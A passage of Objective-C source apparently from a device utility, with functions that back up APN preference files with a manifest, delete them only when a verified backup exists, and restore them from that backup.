        NSString *dest = [dir stringByAppendingPathComponent:name];
        error = nil;
        if (![data writeToFile:dest options:NSDataWritingAtomic error:&error]) {
            MLog(lines, @"%@: backup write failed: %@", name, error.localizedDescription ?: @"?");
            continue;
        }
        [saved addObject:name];
        manifest[name] = @{
            @"size": @(data.length),
            @"mode": @(st.st_mode & 07777),
            @"uid": @(st.st_uid),
            @"gid": @(st.st_gid),
            @"mtime": @(st.st_mtimespec.tv_sec),
        };
        MLog(lines, @"%@: backed up %lu bytes", name, (unsigned long)data.length);
    }
    manifest[@"_saved"] = [saved copy];
    NSString *manifestPath = [dir stringByAppendingPathComponent:@"manifest.plist"];
    BOOL manifestOK = [manifest writeToFile:manifestPath atomically:YES];
    info[@"backupPath"] = dir;
    info[@"manifestPath"] = manifestPath;
    info[@"manifestWritten"] = @(manifestOK);
    info[@"saved"] = [saved copy];
    info[@"manifest"] = manifest;
    if (!manifestOK) MLog(lines, @"manifest write failed");
    if (handle >= 0) MGRelease(handle);
    return MGFinish(lines, info, saved.count > 0 && manifestOK);
}

NSDictionary *hd_apn_delete(NSArray<NSString *> *names, NSString *backupDirectory) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    if (!names.count) {
        MLog(lines, @"no files selected");
        return MGFinish(lines, info, NO);
    }
    NSFileManager *fm = NSFileManager.defaultManager;
    BOOL isDir = NO;
    if (!backupDirectory.length ||
        ![fm fileExistsAtPath:backupDirectory isDirectory:&isDir] || !isDir) {
        MLog(lines, @"a valid backup directory is required before deleting");
        return MGFinish(lines, info, NO);
    }
    int64_t handle = MAAcquireAPNToken(lines, info, YES);
    if (handle == -1) return MGFinish(lines, info, NO);

    NSDictionary *manifest = APNReadManifest(backupDirectory);
    NSArray *saved = [manifest[@"_saved"] isKindOfClass:NSArray.class] ? manifest[@"_saved"] : nil;
    if (!manifest || !saved) {
        MLog(lines, @"backup manifest missing or invalid; refusing to delete");
        if (handle >= 0) MGRelease(handle);
        return MGFinish(lines, info, NO);
    }

    NSMutableArray<NSString *> *deleted = [NSMutableArray array];
    NSMutableArray<NSString *> *failed = [NSMutableArray array];
    NSMutableArray<NSString *> *missingBackup = [NSMutableArray array];
    NSMutableArray<NSString *> *missing = [NSMutableArray array];
    for (NSString *name in names) {
        if (!APNValidName(name)) {
            [failed addObject:name ?: @"(null)"];
            MLog(lines, @"invalid file name: %@", name ?: @"(null)");
            continue;
        }
        NSString *path = [kAPNPrefs stringByAppendingPathComponent:name];
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) != 0) {
            if (errno == ENOENT) {
                [missing addObject:name];
                MLog(lines, @"%@: already absent", name);
            } else {
                [failed addObject:name];
                MLog(lines, @"%@: lstat failed errno=%d", name, errno);
            }
            continue;
        }
        if (S_ISDIR(st.st_mode)) {
            [failed addObject:name];
            MLog(lines, @"%@: is a directory; refusing to delete", name);
            continue;
        }
        if (![saved containsObject:name]) {
            [missingBackup addObject:name];
            MLog(lines, @"%@: not in backup manifest; refusing to delete", name);
            continue;
        }
        NSDictionary *meta = manifest[name];
        if (![meta isKindOfClass:NSDictionary.class]) {
            [missingBackup addObject:name];
            MLog(lines, @"%@: backup metadata missing; refusing to delete", name);
            continue;
        }
        NSString *backup = [backupDirectory stringByAppendingPathComponent:name];
        struct stat bst;
        if (lstat(backup.fileSystemRepresentation, &bst) != 0 || !S_ISREG(bst.st_mode)) {
            [missingBackup addObject:name];
            MLog(lines, @"%@: backup is not a regular file; refusing to delete", name);
            continue;
        }
        if (meta[@"size"] && bst.st_size != [meta[@"size"] longLongValue]) {
            [missingBackup addObject:name];
            MLog(lines, @"%@: backup size mismatch; refusing to delete", name);
            continue;
        }
        errno = 0;
        int rc = unlink(path.fileSystemRepresentation);
        int e = errno;
        if (rc == 0) {
            [deleted addObject:name];
            MLog(lines, @"%@: deleted", name);
        } else {
            [failed addObject:name];
            MLog(lines, @"%@: delete failed errno=%d", name, e);
        }
    }
    if (deleted.count) {
        int fd = open(kAPNPrefs.fileSystemRepresentation, O_RDONLY);
        if (fd >= 0) {
            fsync(fd);
            close(fd);
        }
    }
    info[@"deleted"] = [deleted copy];
    info[@"missing"] = [missing copy];
    info[@"failed"] = [failed copy];
    info[@"missingBackup"] = [missingBackup copy];
    info[@"backupPath"] = backupDirectory;
    if (handle >= 0) MGRelease(handle);
    return MGFinish(lines, info, (deleted.count + missing.count) > 0 &&
                                 failed.count == 0 && missingBackup.count == 0);
}

NSDictionary *hd_apn_restore(NSString *backupDirectory) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    NSFileManager *fm = NSFileManager.defaultManager;
    BOOL isDir = NO;
    if (!backupDirectory.length ||
        ![fm fileExistsAtPath:backupDirectory isDirectory:&isDir] || !isDir) {
        MLog(lines, @"backup directory not found");
        return MGFinish(lines, info, NO);
    }
    int64_t handle = MAAcquireAPNToken(lines, info, YES);
    if (handle == -1) return MGFinish(lines, info, NO);

    NSDictionary *manifest = APNReadManifest(backupDirectory);
    NSArray *saved = [manifest[@"_saved"] isKindOfClass:NSArray.class] ? manifest[@"_saved"] : nil;
    if (!manifest || !saved) {
        MLog(lines, @"backup manifest missing or invalid");
        if (handle >= 0) MGRelease(handle);
        return MGFinish(lines, info, NO);
    }

    NSMutableArray<NSString *> *restored = [NSMutableArray array];
    NSMutableArray<NSString *> *failed = [NSMutableArray array];
    for (NSString *name in saved) {
        if (!APNValidName(name)) {
            [failed addObject:name];
            continue;
        }
        NSDictionary *entry = manifest[name];
        if (![entry isKindOfClass:NSDictionary.class]) {
            [failed addObject:name];
            MLog(lines, @"%@: backup metadata missing", name);
            continue;
        }
        NSString *backup = [backupDirectory stringByAppendingPathComponent:name];
        struct stat bst;
        if (lstat(backup.fileSystemRepresentation, &bst) != 0 || !S_ISREG(bst.st_mode)) {
            [failed addObject:name];
            MLog(lines, @"%@: backup is not a regular file", name);
            continue;
        }
        if (entry[@"size"] && bst.st_size != [entry[@"size"] longLongValue]) {
            [failed addObject:name];
            MLog(lines, @"%@: backup size mismatch", name);
            continue;
        }
        NSData *data = [NSData dataWithContentsOfFile:backup];
        if (!data) {
            [failed addObject:name];
            MLog(lines, @"%@: cannot read backup", name);
            continue;
        }
        NSString *path = [kAPNPrefs stringByAppendingPathComponent:name];
        struct stat existing;
        if (lstat(path.fileSystemRepresentation, &existing) == 0 && S_ISDIR(existing.st_mode)) {
            [failed addObject:name];
            MLog(lines, @"%@: target is a directory; refusing to replace", name);
            continue;
        }
        int e = 0;
        if (APNWriteFileAtomic(path, data, 0644, &e)) {
            [restored addObject:name];
            MLog(lines, @"%@: restored %lu bytes (mode 0644, original mode %@)",
                 name, (unsigned long)data.length, entry[@"mode"] ?: @"?");
        } else {
            [failed addObject:name];
            MLog(lines, @"%@: restore failed errno=%d", name, e);
        }
    }
    info[@"restored"] = [restored copy];
    info[@"failed"] = [failed copy];
    info[@"backupPath"] = backupDirectory;
    if (handle >= 0) MGRelease(handle);
    return MGFinish(lines, info, restored.count > 0 && failed.count == 0);
}
